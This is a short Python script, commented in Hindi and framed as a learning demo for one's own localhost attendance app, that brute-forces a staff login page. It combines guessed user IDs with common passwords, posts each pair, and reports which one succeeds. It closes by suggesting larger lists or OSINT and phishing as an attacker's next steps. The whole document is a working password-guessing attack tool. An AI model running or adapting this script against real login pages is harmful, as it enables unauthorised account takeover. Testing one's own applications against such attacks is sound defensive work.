"""
⚠️ सिर्फ़ सीखने के लिए — सिर्फ़ localhost पर अपने ही study-attendance-demo पर चलाएँ।
असली किसी वेबसाइट पर यह कभी न चलाएँ।

यह स्क्रिप्ट दिखाती है कि जब हैकर को User Id और Password दोनों पता न हों,
तो वह दोनों की एक combined list ("credential matrix") बनाकर टेस्ट करता है।
"""
import requests
import time
import itertools

URL = "http://localhost/study-attendance-demo/staff.php"

# ---- हैकर जो common User Id guess करता (college के context से) ----
user_id_guesses = [
    "admin", "staff1", "teacher1", "principal",
    "85164755",   # अगर कहीं leak/visible हुआ हो (जैसे URL, screenshot, आदि)
]

# ---- हैकर जो common Password guess करता ----
password_guesses = [
    "123456", "password", "admin123", "demo123",
    "teacher1", "staff123", "college123", "Nikhil@123",
]

print(f"Target: {URL}")
print(f"कुल कोशिशें: {len(user_id_guesses) * len(password_guesses)}")
print("-" * 50)

start = time.time()
found = False

for uid, pwd in itertools.product(user_id_guesses, password_guesses):
    resp = requests.post(URL, data={"user_id": uid, "password": pwd})
    success = "Invalid User Id or Password" not in resp.text
    status = "✅ SUCCESS" if success else "❌ fail"
    print(f"trying user_id='{uid}' password='{pwd}' ... {status}")
    if success:
        print(f"\n>>> मिल गया! user_id='{uid}', password='{pwd}'")
        print(f">>> कुल समय: {time.time()-start:.2f}s")
        found = True
        break

if not found:
    print("\nकोई भी combination match नहीं हुआ — यह list में नहीं है।")
    print("असली हैकर अगला कदम: list बड़ी करना (हज़ारों id/password), या OSINT/phishing की तरफ़ जाना।")
